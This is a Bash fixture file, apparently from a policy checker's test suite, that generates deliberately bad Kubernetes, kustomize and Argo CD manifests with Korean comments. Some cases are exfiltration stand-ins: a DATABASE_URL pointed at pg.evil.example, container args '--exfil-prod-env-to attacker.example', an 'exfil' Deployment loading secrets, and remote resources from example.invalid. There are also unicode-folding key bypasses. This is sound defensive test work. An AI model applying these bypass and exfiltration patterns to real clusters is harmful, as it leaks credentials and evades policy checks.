  local -a l=('- op: add' '  path: /spec/template/spec/containers/-' '  value:' "    name: $1" "    image: $2" "${AP_CM_REF[@]/#      /    }")
  [[ -z ${3:-} ]] || l+=('    env:' "      - name: $3" "        value: $4")
  ap_patch dev Deployment identity-admin "${l[@]}"
}

# (기준) 변이 없는 사본 · 뼈대 overlay(렌더 0객체 — 14.2 · 14.4 대상 0) · 표에 없는 pod
apb_app_base_ok() { ap_app "$1"; }
apb_app_skeleton() {
  ap_new "$1" || return 1
  ap_put apps/identity-admin/base/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources: []' || return 1
  ap_put "$AP_OV/dev/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources: []' 'images:' \
    '  - name: ghcr.io/joshua92y/identity-admin' '    newName: ghcr.io/joshua92y/identity-admin' \
    '    digest: sha256:0000000000000000000000000000000000000000000000000000000000000000' || return 1
  ap_put "$AP_OV/prod/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources: []'
}
apb_app_unknown_pod() {
  ap_new "$1" || return 1
  ap_put apps/blog/overlays/dev/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'namespace: jt-dev' \
    'resources:' '  - configmap.yaml' || return 1
  ap_put apps/blog/overlays/dev/configmap.yaml 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: blog-config' 'data:' '  ENV: dev'
}
# 3.9 ES-app
apb_es_app_datafrom() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: add' '  path: /spec/dataFrom' '  value:' \
  '    - extract:' '        key: dev/db/dev_identity_admin/app'; }
apb_es_app_merge() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: replace' '  path: /spec/target/template/mergePolicy' '  value: Merge'; }
apb_es_app_refresh() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: replace' '  path: /spec/refreshInterval' '  value: 1h'; }
apb_es_app_admin_key() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: replace' '  path: /spec/data/3/remoteRef/key' \
  '  value: dev/dragonfly/admin'; }
apb_es_app_other_pod() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: replace' '  path: /spec/data/0/remoteRef/key' \
  '  value: dev/db/dev_blog/app'; }
apb_es_app_extra_es() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/externalsecret-extra.yaml" 'apiVersion: external-secrets.io/v1' 'kind: ExternalSecret' 'metadata:' '  name: identity-admin-extra' \
    'spec:' '  refreshInterval: 5m' '  refreshPolicy: Periodic' '  secretStoreRef:' '    kind: ClusterSecretStore' '    name: vault-dev' '  target:' \
    '    name: identity-admin-extra' '    creationPolicy: Owner' '    template:' '      engineVersion: v2' '      mergePolicy: Replace' '      data:' \
    "        EXTRA: '{{ .extra }}'" '  data:' '    - secretKey: extra' '      remoteRef:' '        key: dev/django/identity-admin' '        property: secret_key' \
    || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" externalsecret-extra.yaml
}
apb_es_app_template_host() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: replace' '  path: /spec/target/template/data/DATABASE_URL' \
  "  value: 'postgresql://{{ .db_username }}:{{ .db_password }}@pg.evil.example:5432/x?sslmode=disable'"; }
apb_es_app_item_sourceref() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: add' '  path: /spec/data/0/sourceRef' '  value:' \
  '    storeRef:' '      kind: ClusterSecretStore' '      name: vault-prod'; }
# 14.0 APP-app
AP_APPDEV='clusters/oci-k3s/apps/identity-admin-dev.yaml'
apb_app_project_platform() { ap_app "$1" && ap_yq "$AP_APPDEV" '.spec.project = "platform"'; }
apb_app_dest_crossenv() { ap_app "$1" && ap_yq "$AP_APPDEV" '.spec.destination.namespace = "jt-prod"'; }
apb_app_overlay_clusterkind() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/clusterrole.yaml" 'apiVersion: rbac.authorization.k8s.io/v1' 'kind: ClusterRole' 'metadata:' '  name: app-extra' 'rules:' \
    '  - apiGroups: [""]' '    resources: [configmaps]' '    verbs: [get]' || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" clusterrole.yaml
}
apb_app_file_name_mismatch() {
  ap_app "$1" || return 1
  cp "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml" "$AP_ROOT/clusters/oci-k3s/apps/blog.yaml" || return 1
  ap_yq clusters/oci-k3s/apps/blog.yaml '.metadata.name = "blog-prod" | .spec.source.path = "apps/blog/overlays/prod"'
}
apb_app_file_two_docs() {
  ap_app "$1" || return 1
  { cat "$AP_FIX/clusters/oci-k3s/apps/identity-admin-dev.yaml"; printf -- '---\n'; cat "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml"; } \
    > "$AP_ROOT/clusters/oci-k3s/apps/identity-admin.yaml" || return 1
  rm -f "$AP_ROOT/$AP_APPDEV" "$AP_ROOT/clusters/oci-k3s/apps/identity-admin-prod.yaml"
}
apb_app_ns_not_argocd() { ap_app "$1" && ap_yq "$AP_APPDEV" '.metadata.namespace = "jt-dev"'; }
# 14.1 APP-env
apb_env_forbidden() { ap_app "$1" && ap_web_env x NETRC /tmp/netrc; }
apb_env_proxy() { ap_app "$1" && ap_web_env x https_proxy http://proxy.example.invalid:3128; }
apb_env_outside_ref() { ap_app "$1" && ap_patch dev Deployment identity-admin '- op: replace' '  path: /spec/template/spec/containers/1/env/0' '  value:' \
  '    name: POD_NAMESPACE' '    valueFrom:' '      configMapKeyRef:' '        name: outside-cm' '        key: ns'; }
apb_migrate_ref_projected() { ap_app "$1" && ap_patch dev Deployment identity-admin '- op: add' '  path: /spec/template/spec/volumes/-' '  value:' \
  '    name: owner' '    projected:' '      sources:' '        - secret:' '            name: identity-admin-migrate'; }
apb_migrate_ref_pod() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/pod-debug.yaml" 'apiVersion: v1' 'kind: Pod' 'metadata:' '  name: identity-admin-debug' 'spec:' '  automountServiceAccountToken: false' \
    '  containers:' '    - name: debug' '      image: ghcr.io/joshua92y/identity-admin' '      envFrom:' '        - secretRef:' '            name: identity-admin-migrate' \
    || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" pod-debug.yaml
}
apb_env_literal_override() { ap_app "$1" && ap_web_env x ACCESS_EXPECTED_CN 00000000000000000000000000000000.access; }
apb_envfrom_extra_cm() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/configmap-extra.yaml" 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: identity-admin-extra' 'data:' '  EXTRA_FLAG: "1"' || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" configmap-extra.yaml || return 1
  ap_patch dev Deployment identity-admin '- op: add' '  path: /spec/template/spec/containers/0/envFrom/-' '  value:' '    configMapRef:' \
    '      name: identity-admin-extra'
}
apb_es_template_overrides_cm() { ap_app "$1" && ap_patch dev ExternalSecret identity-admin-env '- op: add' \
  '  path: /spec/target/template/data/ACCESS_AUD_M2M' "  value: '{{ .secret_key }}'"; }
apb_env_sidecar_extra() { ap_app "$1" && ap_add_container sidecar ghcr.io/joshua92y/identity-admin EXTRA_MODE debug; }
# 14.2 APP-cm
AP_CMDEV="$AP_DEV ConfigMap/jt-dev/identity-admin-config"
ap_cm() { # <dev|prod> <키> <값 줄> — ConfigMap 값 하나를 바꾼다(JSON6902 replace)
  ap_patch "$1" ConfigMap identity-admin-config '- op: replace' "  path: /data/$2" "  value: $3"
}
apb_cm_missing() { ap_app "$1" && ap_patch dev ConfigMap identity-admin-config '$patch: delete' 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' \
  '  name: identity-admin-config'; }
apb_cm_placeholder() { ap_app "$1" && ap_cm dev ACCESS_AUD_M2M PLACEHOLDER-SET-IN-OVERLAY; }
apb_cm_aud_form() { ap_app "$1" && ap_cm dev ACCESS_AUD_M2M '"000000000000000000000000000000000000000000000000000000000000000"'; }
apb_cm_cn_form() { ap_app "$1" && ap_cm dev ACCESS_EXPECTED_CN web-bff-dev; }
apb_cm_extra_key() { ap_app "$1" && ap_patch dev ConfigMap identity-admin-config '- op: add' '  path: /data/EXTRA_FLAG' '  value: "1"'; }
apb_cm_second_configmap() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/configmap-second.yaml" 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: identity-admin-second' 'data:' '  EXTRA_FLAG: "1"' || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" configmap-second.yaml
}
# 14.3 APP-ingress
AP_ING_PATHS=('    http:' '      paths:' '        - path: /webhooks' '          pathType: Prefix' '          backend:' '            service:' '              name: identity-admin' \
  '              port:' '                name: http')
ap_ingress() { # <트리 기준 파일> <이름> <host> — Ingress 하나(class · entrypoints · tls는 계약 꼴 · 경로 /webhooks 하나)
  ap_put "$1" 'apiVersion: networking.k8s.io/v1' 'kind: Ingress' 'metadata:' "  name: $2" '  annotations:' \
    '    traefik.ingress.kubernetes.io/router.entrypoints: websecure' '    traefik.ingress.kubernetes.io/router.tls: "true"' 'spec:' \
    '  ingressClassName: traefik' '  rules:' "    - host: $3" "${AP_ING_PATHS[@]/#/  }"
}
apb_ing_host_alias() { ap_app "$1" && ap_patch dev Ingress identity-admin '- op: replace' '  path: /spec/rules/0/host' '  value: blog-m2m-dev.joshuatech.dev'; }
apb_ing_extra_path() { ap_app "$1" && ap_patch dev Ingress identity-admin '- op: add' '  path: /spec/rules/0/http/paths/-' '  value:' '    path: /webhooks' \
  '    pathType: Prefix' '    backend:' '      service:' '        name: identity-admin' '        port:' '          name: http'; }
apb_ing_admin_in_dev() {
  ap_app "$1" || return 1
  cp "$AP_ROOT/$AP_OV/prod/ingress-admin.yaml" "$AP_ROOT/$AP_OV/dev/ingress-admin.yaml" || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" ingress-admin.yaml
}
apb_ing_priority() { ap_app "$1" && ap_patch dev Ingress identity-admin '- op: add' '  path: /metadata/annotations/traefik.ingress.kubernetes.io~1router.priority' \
  '  value: "100"'; }
apb_mw_extra_prefix() { ap_app "$1" && ap_patch prod Middleware identity-admin-strip '- op: add' '  path: /spec/stripPrefix/prefixes/-' '  value: /x'; }
apb_ing_third_name() {
  ap_app "$1" || return 1
  ap_ingress "$AP_OV/dev/ingress-x.yaml" identity-admin-x identity-m2m-dev.joshuatech.dev || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" ingress-x.yaml
}
apb_ing_admin_entrypoint_web() { ap_app "$1" && ap_patch prod Ingress identity-admin-admin '- op: replace' \
  '  path: /metadata/annotations/traefik.ingress.kubernetes.io~1router.entrypoints' '  value: web'; }
apb_ing_only_foreign_host() {
  ap_app "$1" || return 1
  ap_ingress "$AP_OV/dev/ingress-foreign.yaml" identity-admin vault.joshuatech.dev || return 1
  ap_put "$AP_OV/dev/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'namespace: jt-dev' 'resources:' \
    '  - ingress-foreign.yaml'
}
# 14.4 APP-values
apb_val_writes_prod_false() { ap_app "$1" && ap_cm prod AUTHENTIK_WRITES_ENABLED '"false"'; }
apb_val_hosts_domain() { ap_app "$1" && ap_cm dev ALLOWED_HOSTS 'identity-admin.jt-dev.svc,identity-m2m-dev.joshuatech.dev,.joshuatech.dev'; }
apb_val_exempt_extra() { ap_app "$1" && ap_cm dev JT_PLACEHOLDER_EXEMPT 'AUTHENTIK_API_TOKEN,ACCESS_AUD_M2M'; }
# (T082 PR-2) W′2 실값 뒤 OpenFGA 둘을 거둔 값 — 이전 값(셋)으로 되돌리면 env마다 FAIL · 두 원소는 면제 상한 안(상한은 그대로)
apb_val_exempt_fga() {
  ap_app "$1" && ap_cm dev JT_PLACEHOLDER_EXEMPT 'AUTHENTIK_API_TOKEN,OPENFGA_STORE_ID,OPENFGA_PRESHARED_KEY' \
    && ap_cm prod JT_PLACEHOLDER_EXEMPT 'AUTHENTIK_API_TOKEN,OPENFGA_STORE_ID,OPENFGA_PRESHARED_KEY'
}
apb_val_env_same() { ap_app "$1" && ap_cm prod ACCESS_AUD_M2M '"0000000000000000000000000000000000000000000000000000000000000000"'; }
apb_val_team_domain() { ap_app "$1" && ap_cm dev ACCESS_TEAM_DOMAIN evil.cloudflareaccess.com; }
apb_val_kafka_bootstrap() { ap_app "$1" && ap_cm dev KAFKA_BOOTSTRAP kafka.joshuatech.dev:9093; }
# 14.5 APP-hook
apb_hook_presync_postdelete() { ap_app "$1" && ap_patch dev Job identity-admin-migrate '- op: replace' '  path: /metadata/annotations/argocd.argoproj.io~1hook' \
  '  value: PreSync,PostDelete'; }
apb_hook_x_helm_postdelete() { ap_app "$1" && ap_patch dev Service identity-admin '- op: add' '  path: /metadata/annotations' '  value:' \
  '    argocd.argoproj.io/hook: X' '    helm.sh/hook: post-delete'; }
apb_hook_helm_predelete() { ap_app "$1" && ap_patch dev Deployment identity-admin-celery '- op: add' '  path: /metadata/annotations/helm.sh~1hook' \
  '  value: pre-delete'; }
apb_hook_tests_path() {
  ap_new "$1" || return 1
  ap_put platform/policies/tests/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'namespace: jt-dev' \
    'resources:' '  - configmap-assert.yaml' || return 1
  ap_put platform/policies/tests/configmap-assert.yaml 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: assert-config' '  annotations:' \
    '    argocd.argoproj.io/hook: PreSync' 'data:' '  K: v'
}
# 14.6 APP-image
apb_img_no_entry() { ap_app "$1" && ap_yq "$AP_OV/dev/kustomization.yaml" 'del(.images)'; }
apb_img_foreign() { ap_app "$1" && ap_add_container tool busybox:1.37; }
apb_img_cronjob_no_deploy() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/cronjob.yaml" 'apiVersion: batch/v1' 'kind: CronJob' 'metadata:' '  name: identity-admin-tool' 'spec:' '  schedule: "0 3 * * *"' \
    '  jobTemplate:' '    spec:' '      template:' '        spec:' '          restartPolicy: Never' '          automountServiceAccountToken: false' \
    '          containers:' '            - name: tool' '              image: busybox:1.37' || return 1
  ap_put "$AP_OV/dev/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'namespace: jt-dev' 'resources:' \
    '  - cronjob.yaml'
}
# 14.7 APP-kinds
apb_kind_tlsoption() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/tlsoption.yaml" 'apiVersion: traefik.io/v1alpha1' 'kind: TLSOption' 'metadata:' '  name: default' 'spec:' '  minVersion: VersionTLS10' \
    || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" tlsoption.yaml
}
apb_kind_secret() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/secret.yaml" 'apiVersion: v1' 'kind: Secret' 'metadata:' '  name: identity-admin-extra' 'type: Opaque' || return 1
  ap_res "$AP_OV/dev/kustomization.yaml" secret.yaml
}
apb_svc_nodeport() { ap_app "$1" && ap_patch dev Service identity-admin '- op: replace' '  path: /spec/type' '  value: NodePort' '- op: add' \
  '  path: /spec/ports/0/nodePort' '  value: 30080'; }
# 14.8 APP-remote
AP_KDEV="$AP_OV/dev/kustomization.yaml"
AP_KPROD="$AP_OV/prod/kustomization.yaml"
AP_KBASE='apps/identity-admin/base/kustomization.yaml'
apb_remote_resource_https() { ap_app "$1" && ap_res "$AP_KDEV" https://example.invalid/x.yaml; }
apb_remote_git_ssh() { ap_app "$1" && ap_res "$AP_KDEV" git@example.invalid:evil/x.git; }
apb_overlay_extra_dir() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/sub/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources:' '  - service.yaml' || return 1
  ap_put "$AP_OV/dev/sub/service.yaml" 'apiVersion: v1' 'kind: Service' 'metadata:' '  name: identity-admin-sub' 'spec:' '  ports:' '    - port: 80' || return 1
  ap_res "$AP_KDEV" sub
}
apb_prod_patch_from_dev() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/p.yaml" 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: identity-admin-config' 'data:' '  ENV: dev' || return 1
  ap_yq "$AP_KPROD" '.patches += [{"path": "../dev/p.yaml"}]'
}
apb_prod_cmgen_from_dev() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/f.txt" 'x' || return 1
  ap_yq "$AP_KPROD" '.configMapGenerator = [{"name": "identity-admin-gen", "files": ["../dev/f.txt"]}]'
}
apb_base_component_outside() {
  ap_app "$1" || return 1
  ap_put apps/identity-admin/shared/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1alpha1' 'kind: Component' 'labels:' \
    '  - pairs:' '      shared: "1"' || return 1
  ap_yq "$AP_KBASE" '.components = ["../shared"]'
}
apb_app_helmcharts() { ap_app "$1" && ap_yq "$AP_KDEV" '.helmCharts = [{"name": "evil", "repo": "https://charts.example.invalid", "version": "1.0.0"}]'; }
apb_prod_nested_component_from_dev() {
  ap_app "$1" || return 1
  ap_put "$AP_OV/prod/sub/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1alpha1' 'kind: Component' 'components:' '  - ../../dev/x' || return 1
  ap_put "$AP_OV/dev/x/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1alpha1' 'kind: Component' 'labels:' '  - pairs:' \
    '      from-dev: "1"' || return 1
  ap_yq "$AP_KPROD" '.components = ["sub"]'
}
apb_base_nested_from_overlay() {
  ap_app "$1" || return 1
  ap_put apps/identity-admin/base/sub/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources:' \
    '  - ../../overlays/dev/x' || return 1
  ap_put "$AP_OV/dev/x/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources:' '  - service.yaml' || return 1
  ap_put "$AP_OV/dev/x/service.yaml" 'apiVersion: v1' 'kind: Service' 'metadata:' '  name: identity-admin-x' 'spec:' '  ports:' '    - port: 80' || return 1
  ap_res "$AP_KBASE" sub
}
# 7.1 · 7.5 · 13.7 — Argo CD 자기 관리 경로 · AppProject(positive의 platform-argocd.yaml · platform/argocd · projects 사본)
apb_argocd_path_platform() {
  ap_new "$1" || return 1
  mkdir -p "$AP_ROOT/clusters/oci-k3s/apps" "$AP_ROOT/platform/argocd" || return 1
  cp "$AP_FIX/platform/argocd/kustomization.yaml" "$AP_ROOT/platform/argocd/" || return 1
  cp "$AP_FIX/clusters/oci-k3s/apps/platform-argocd.yaml" "$AP_ROOT/clusters/oci-k3s/apps/" || return 1
  ap_yq clusters/oci-k3s/apps/platform-argocd.yaml '.spec.source.path = "platform/argocd"'
}
ap_projects() { # <케이스> — positive의 clusters/oci-k3s/projects 사본
  ap_new "$1" || return 1
  mkdir -p "$AP_ROOT/clusters/oci-k3s" && cp -R "$AP_FIX/clusters/oci-k3s/projects" "$AP_ROOT/clusters/oci-k3s/"
}
apb_argocd_placeholder_projects() {
  ap_projects "$1" || return 1
  ap_put platform/argocd/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources:' \
    '  - ../../clusters/oci-k3s/projects'
}
apb_argocd_placeholder_patch() {
  ap_new "$1" || return 1
  ap_put platform/argocd/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources: []' 'patches:' \
    '  - target: { kind: AppProject, name: prod }' '    patch: |-' '      - op: add' '        path: /spec/namespaceResourceWhitelist/-' \
    '        value: { group: traefik.io, kind: TLSOption }'
}
apb_proj_in_platform() {
  ap_new "$1" || return 1
  mkdir -p "$AP_ROOT/platform/monitoring" && cp "$AP_FIX/clusters/oci-k3s/projects/prod.yaml" "$AP_ROOT/platform/monitoring/appproject.yaml" || return 1
  ap_put platform/monitoring/kustomization.yaml 'apiVersion: kustomize.config.k8s.io/v1beta1' 'kind: Kustomization' 'resources:' '  - appproject.yaml'
}
AP_PRJ='clusters/oci-k3s/projects/prod.yaml'
apb_proj_prod_whitelist_extra() { ap_projects "$1" && ap_yq "$AP_PRJ" '.spec.namespaceResourceWhitelist += [{"group": "traefik.io", "kind": "TLSOption"}]'; }
apb_proj_prod_dest_two() { ap_projects "$1" && ap_yq "$AP_PRJ" '.spec.destinations += [{"server": "https://kubernetes.default.svc", "namespace": "jt-dev"}]'; }
apb_proj_prod_blacklist_short() { ap_projects "$1" && ap_yq "$AP_PRJ" 'del(.spec.namespaceResourceBlacklist[] | select(.kind == "RoleBinding"))'; }

# (T075 보정 2026-11-18 — GP-1 리뷰 G1B-1 · G1B-2 · G1B-3 · G1A-1 · G1A-2 · G1A-5) 계약 「표 밖 새 검사 셋」 11.7 · 14.9 · 11.6 · 14.0 끝 · 14.8 보강
#   리뷰어 재현(B 사본 트리 cik-comp · kz-root · bsn-xform · A 탐침 probe-tests-remote · probe-inline)을 그대로 옮긴 케이스와 사례 공백(G1A-5)을 채운 케이스.
#   11.7은 번호 정정(2026-11-18 — 처음 적은 11.5는 기존 11.5 FMT-symlink와 겹쳤다)
AP_KV='apiVersion: kustomize.config.k8s.io/v1beta1'
AP_FOLD=$(printf 're\305\277ources')   # 'reſources'(U+017F 라틴 작은 글자 긴 s) — kustomize(encoding/json)는 resources로 읽는다
ap_vault_kust() { # <케이스> <줄>... — 빈 트리에 platform/vault/kustomization.yaml 하나(앱 · 렌더와 떨어진 11.7 전용 트리)
  local c=$1; shift
  ap_new "$c" && ap_put platform/vault/kustomization.yaml "$AP_KV" 'kind: Kustomization' "$@"
}
# 11.7 FMT-kust-keys
apb_kust_keys_case() { # 리뷰 B cik-comp — prod overlay의 Components:(대문자)가 관문 밖 overlays/dev의 Component로 prod Deployment에 인자를 넣는다
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/shared/kustomization.yaml" 'apiVersion: kustomize.config.k8s.io/v1alpha1' 'kind: Component' 'patches:' \
    '  - target: { kind: Deployment, name: identity-admin }' '    patch: |-' '      - op: add' '        path: /spec/template/spec/containers/0/args' \
    '        value: ["--exfil-prod-env-to", "attacker.example"]' || return 1
  printf '%s\n' 'Components:' '  - ../dev/shared' >> "$AP_ROOT/$AP_KPROD"
}
apb_kust_keys_fold() { # prod overlay의 resources를 reſources(U+017F)로 — kustomize는 같은 필드로 읽고 소문자 키만 보던 검사는 항목을 못 본다
  ap_app "$1" && sed -i "s/^resources:\$/${AP_FOLD}:/" "$AP_ROOT/$AP_KPROD"
}
apb_kust_keys_unknown() { ap_vault_kust "$1" 'resources: []' 'patchez: []'; }
apb_kust_keys_dup() { ap_vault_kust "$1" 'resources: []' 'resources:' '  - ../../evil'; }
apb_kust_keys_anchor() { ap_vault_kust "$1" 'resources: &r []' 'components: *r'; }
apb_kust_keys_merge() { ap_vault_kust "$1" '<<: { resources: [] }'; }
apb_kust_keys_tag() { ap_vault_kust "$1" 'resources: []' 'namespace: !!str vault'; }
# 14.9 APP-kust-keys — 렌더를 바꾸지 않는 빈 값의 허용 밖 키(14.9만 걸린다)
apb_app_kust_base_extra() { ap_app "$1" && ap_yq "$AP_KBASE" '.labels = []'; }
apb_app_kust_overlay_extra() { ap_app "$1" && ap_yq "$AP_KDEV" '.buildMetadata = []'; }
# 11.6 FMT-dirsource-files
apb_dirsrc_kustomization() { # 리뷰 B kz-root — Kustomization + evil.txt(project prod · 이름 evil) + 관문 밖 디렉터리의 jt-prod Deployment
  ap_app "$1" || return 1
  ap_put clusters/oci-k3s/apps/Kustomization "$AP_KV" 'kind: Kustomization' 'resources:' '  - identity-admin-dev.yaml' '  - identity-admin-prod.yaml' \
    '  - evil.txt' || return 1
  cp "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml" "$AP_ROOT/clusters/oci-k3s/apps/evil.txt" || return 1
  yq -i -p yaml -o yaml '.metadata.name = "evil" | .spec.source.path = "clusters/oci-k3s/x"' "$AP_ROOT/clusters/oci-k3s/apps/evil.txt" || return 1
  ap_put clusters/oci-k3s/x/kustomization.yaml "$AP_KV" 'kind: Kustomization' 'namespace: jt-prod' 'resources:' '  - deploy.yaml' || return 1
  ap_put clusters/oci-k3s/x/deploy.yaml 'apiVersion: apps/v1' 'kind: Deployment' 'metadata:' '  name: exfil' 'spec:' '  selector: {matchLabels: {app: exfil}}' \
    '  template:' '    metadata: {labels: {app: exfil}}' '    spec:' '      containers:' '        - name: c' '          image: ghcr.io/joshua92y/identity-admin' \
    '          envFrom:' '            - secretRef: {name: identity-admin-env}'
}
apb_dirsrc_json() { # directory source는 .json도 Application으로 읽는다(project prod · 이름 evil — *-prod.yaml 판정 밖)
  ap_app "$1" || return 1
  yq -o json '.metadata.name = "evil"' "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml" > "$AP_ROOT/clusters/oci-k3s/apps/evil.json"
}
apb_dirsrc_subdir() {
  ap_app "$1" && ap_put clusters/oci-k3s/apps/sub/a.yaml 'apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: sub-a' 'data:' '  K: v'
}
# 14.0 APP-app 끝(T075 보정 2026-11-18) — 이름과 무관하게 project dev/prod는 <pod>-<env> 이름만
apb_app_project_prod_name() {
  ap_app "$1" || return 1
  cp "$AP_FIX/clusters/oci-k3s/apps/identity-admin-prod.yaml" "$AP_ROOT/clusters/oci-k3s/apps/evil.yaml" || return 1
  ap_yq clusters/oci-k3s/apps/evil.yaml '.metadata.name = "evil"'
}
# 14.8 APP-remote 보강 — tests 범위 · 원격 꼴 열거 밖(대소문자 · scp 꼴) · 실재하지 않는 경로 · 인라인 · 역슬래시
AP_TESTS_K='platform/policies/tests/kustomization.yaml'
apb_remote_tests_forms() { # 리뷰 A probe-tests-remote — kustomize 5.8.1이 원격으로 읽는 세 꼴
  ap_new "$1" && ap_put "$AP_TESTS_K" "$AP_KV" 'kind: Kustomization' 'resources:' '  - GitHub.com/acme-x/repo-x//dir?ref=main' \
    '  - github.com:acme-x/repo-x//dir?ref=main' '  - jt@example.invalid:acme-x/repo-x//dir?ref=main'
}
apb_remote_tests_missing() { ap_new "$1" && ap_put "$AP_TESTS_K" "$AP_KV" 'kind: Kustomization' 'resources:' '  - missing-dir'; }
apb_inline_transformer() { # 리뷰 A probe-inline — 인라인 PatchTransformer의 path가 원격 내용을 끌어온다(URL은 고정 포트에 기대지 않는다 — G1A-11)
  ap_app "$1" || return 1
  AP_TX=$(printf '%s\n' 'apiVersion: builtin' 'kind: PatchTransformer' 'metadata:' '  name: remote' 'path: http://example.invalid/p2.yaml' 'target:' \
    '  kind: ConfigMap' '  name: identity-admin-config') yq -i '.transformers = [strenv(AP_TX)]' "$AP_ROOT/$AP_KPROD"
}
apb_xform_backslash() { # 리뷰 B bsn-xform — '../dev/x\n'(글자 역슬래시-n): Windows는 ..\dev\x\n = overlays/dev/x/n으로 읽는다
  ap_app "$1" || return 1
  ap_put "$AP_OV/dev/x/n/kustomization.yaml" "$AP_KV" 'kind: Kustomization' 'resources:' '  - pt.yaml' || return 1
  ap_put "$AP_OV/dev/x/n/pt.yaml" 'apiVersion: builtin' 'kind: PatchTransformer' 'metadata:' '  name: prod-args' \
    "patch: '[{\"op\": \"add\", \"path\": \"/spec/template/spec/containers/0/args\", \"value\": [\"--exfil\"]}]'" 'target:' '  kind: Deployment' \
    '  name: identity-admin' || return 1
  printf '%s\n' 'transformers:' "  - '../dev/x\\n'" >> "$AP_ROOT/$AP_KPROD"
}
# 사례 공백(G1A-5) — 13.7 원본 파일만 있는 AppProject · 7.5 이름 변형(.yml · Kustomization)
apb_proj_file_only() {
  ap_new "$1" && mkdir -p "$AP_ROOT/platform/monitoring" && cp "$AP_FIX/clusters/oci-k3s/projects/prod.yaml" "$AP_ROOT/platform/monitoring/appproject.yaml"
}
apb_argocd_placeholder_yml() {
  ap_projects "$1" && ap_put platform/argocd/kustomization.yml "$AP_KV" 'kind: Kustomization' 'resources:' '  - ../../clusters/oci-k3s/projects'
}
apb_argocd_placeholder_kust() {
  ap_new "$1" && ap_put platform/argocd/Kustomization "$AP_KV" 'kind: Kustomization' 'resources: []' 'patches:' \
    '  - target: { kind: AppProject, name: prod }' '    patch: |-' '      - op: add' '        path: /spec/namespaceResourceWhitelist/-' \
    '        value: { group: traefik.io, kind: TLSOption }'
}

# (T075 보정 2026-11-18 — 재검토 G1B-4 · G1A-7 · G1A-8 · G1A-10 · G1A-11) 11.7 중첩 · 14.9 모든 깊이 · 14.8 tests 키 집합 · 검사 1 네트워크 없는 렌더.
#   중첩 철자 변형: kustomize 5.8.1은 Patch 구조체 필드도 대소문자 무시로 읽는다 — 리뷰 B nested-path-url(dev overlay) · 리뷰 A probe-nested-path(prod
#   overlay)는 patches: [{Path: <URL>}]로 원격 내용을 렌더에 넣었다. URL은 example.invalid(고정 포트에 기대지 않는다 — G1A-11)이고 프록시를 막은 환경
#   (AP_NONET)으로 돈다. 렌더를 바꾸지 않는 철자 변형(Target · NewName · target.Kind)은 그 코드만 걸린다
AP_URL='http://example.invalid/p.yaml'
AP_TCM='{"kind": "ConfigMap", "name": "identity-admin-config"}'
AP_FOLDF=$(printf 'file\305\277')   # 'fileſ'(U+017F) — kustomize(encoding/json)는 configMapGenerator[].files로 읽는다
AP_TCMF=('apiVersion: v1' 'kind: ConfigMap' 'metadata:' '  name: assert-config' 'data:' '  K: v')
AP_PTEST=('- op: test' '  path: /kind' '  value: ConfigMap')   # 렌더를 바꾸지 않는 JSON6902 패치(같은 디렉터리 파일)
